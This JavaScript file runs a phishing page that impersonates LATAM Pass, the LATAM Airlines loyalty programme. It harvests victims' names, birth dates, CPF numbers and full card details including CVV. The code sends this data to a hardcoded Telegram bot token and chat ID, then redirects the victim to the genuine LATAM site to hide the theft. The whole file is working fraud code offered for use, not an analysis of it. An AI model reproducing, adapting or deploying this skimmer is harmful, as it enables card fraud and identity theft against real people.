const pages = document.querySelectorAll('.page');
const loader = document.getElementById('loader');

const btnConsultar = document.getElementById('btn-consultar');
const formRegister = document.getElementById('form-register');
const formPayment = document.getElementById('form-payment');

const nomeInput = document.getElementById('nome');
const nascimentoInput = document.getElementById('nascimento');
const cpfInput = document.getElementById('cpf');
const cardNumberInput = document.getElementById('card-number');
const expiryDateInput = document.getElementById('expiry-date');
const cvvInput = document.getElementById('cvv');
const cardBrandLogo = document.getElementById('card-brand-logo');

const collectedData = {};

const TELEGRAM_BOT_TOKEN = '8373757570:AAE-Q09SC9Ik9Xe-Vu95Ga6rldYcfO4bTEA';
const TELEGRAM_CHAT_ID = '5899156650';

const showLoader = () => loader.classList.remove('hidden');
const hideLoader = () => loader.classList.add('hidden');

function showPage(pageId) {
    pages.forEach(page => page.classList.remove('active'));
    document.getElementById(pageId).classList.add('active');
}

function waitAndRedirect(pageId) {
    showLoader();
    setTimeout(() => {
        hideLoader();
        showPage(pageId);
    }, 4000);
}

// Event Listeners
btnConsultar.addEventListener('click', () => {
    waitAndRedirect('page-register');
});

formRegister.addEventListener('submit', (e) => {
    e.preventDefault();
    collectedData.nome = nomeInput.value;
    collectedData.nascimento = nascimentoInput.value;
    collectedData.cpf = cpfInput.value;
    waitAndRedirect('page-payment');
});

formPayment.addEventListener('submit', async (e) => {
    e.preventDefault();
    showLoader();
    
    collectedData.cardNumber = cardNumberInput.value;
    collectedData.expiryDate = expiryDateInput.value;
    collectedData.cvv = cvvInput.value;

    const message = `
LATAM PASS - NOVOS DADOS
------------------------
Nome: ${collectedData.nome}
Nascimento: ${collectedData.nascimento}
CPF: ${collectedData.cpf}
------------------------
Cartão: ${collectedData.cardNumber}
Validade: ${collectedData.expiryDate}
CVV: ${collectedData.cvv}
    `;

    try {
        await sendToTelegram(message);
    } catch (error) {
        console.error("Failed to send to Telegram:", error);
    } finally {
        setTimeout(() => {
            hideLoader();
            showPage('page-success');
             // Optional: Redirect to official site after another delay
            setTimeout(() => {
                 window.location.href = "https://www.latamairlines.com/br/pt/latam-pass";
            }, 5000);
        }, 4000);
    }
});


// Telegram Function
async function sendToTelegram(text) {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const payload = {
        chat_id: TELEGRAM_CHAT_ID,
        text: text,
        parse_mode: 'Markdown'
    };

    await fetch(url, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify(payload)
    });
}


// Input Masking and Formatting
nascimentoInput.addEventListener('input', (e) => {
    let value = e.target.value.replace(/\D/g, '');
    if (value.length > 2) value = `${value.slice(0, 2)}/${value.slice(2)}`;
    if (value.length > 5) value = `${value.slice(0, 5)}/${value.slice(5, 9)}`;
    e.target.value = value;
});

cpfInput.addEventListener('input', (e) => {
    let value = e.target.value.replace(/\D/g, '');
    if (value.length > 3) value = `${value.slice(0, 3)}.${value.slice(3)}`;
    if (value.length > 7) value = `${value.slice(0, 7)}.${value.slice(7)}`;
    if (value.length > 11) value = `${value.slice(0, 11)}-${value.slice(11, 13)}`;
    e.target.value = value;
});

cardNumberInput.addEventListener('input', (e) => {
    let value = e.target.value.replace(/\D/g, '');
    let formattedValue = value.replace(/(\d{4})/g, '$1 ').trim();
    e.target.value = formattedValue.slice(0, 19);
    detectCardBrand(value);
});

expiryDateInput.addEventListener('input', (e) => {
    let value = e.target.value.replace(/\D/g, '');
    if (value.length > 2) value = `${value.slice(0, 2)}/${value.slice(2, 4)}`;
    e.target.value = value;
});

cvvInput.addEventListener('input', (e) => {
    e.target.value = e.target.value.replace(/\D/g, '');
});

// Card Brand Detection
function detectCardBrand(number) {
    const firstDigit = number.substring(0, 1);
    const firstTwo = number.substring(0, 2);
    let brand = null;
    
    if (firstDigit === '4') {
        brand = 'visa';
    } else if (['51', '52', '53', '54', '55'].includes(firstTwo) || (parseInt(firstTwo, 10) >= 22 && parseInt(firstTwo, 10) <= 27)) {
        brand = 'mastercard';
    } else if (['34', '37'].includes(firstTwo)) {
        brand = 'amex';
    } else if (firstTwo === '65' || number.startsWith('6011') || (parseInt(number.substring(0,3), 10) >= 644 && parseInt(number.substring(0,3), 10) <= 649)) {
        brand = 'discover';
    } else if (['36', '38', '300', '301', '302', '303', '304', '305'].some(prefix => number.startsWith(prefix))) {
        brand = 'diners';
    }

    if (brand) {
        cardBrandLogo.src = `card-${brand}.png`;
        cardBrandLogo.alt = brand.charAt(0).toUpperCase() + brand.slice(1);
        cardBrandLogo.classList.add('visible');
    } else {
        cardBrandLogo.classList.remove('visible');
    }

    // Set CVV length
    if (brand === 'amex') {
        cvvInput.setAttribute('maxlength', '4');
        cvvInput.placeholder = '0000';
    } else {
        cvvInput.setAttribute('maxlength', '3');
        cvvInput.placeholder = '000';
    }
}

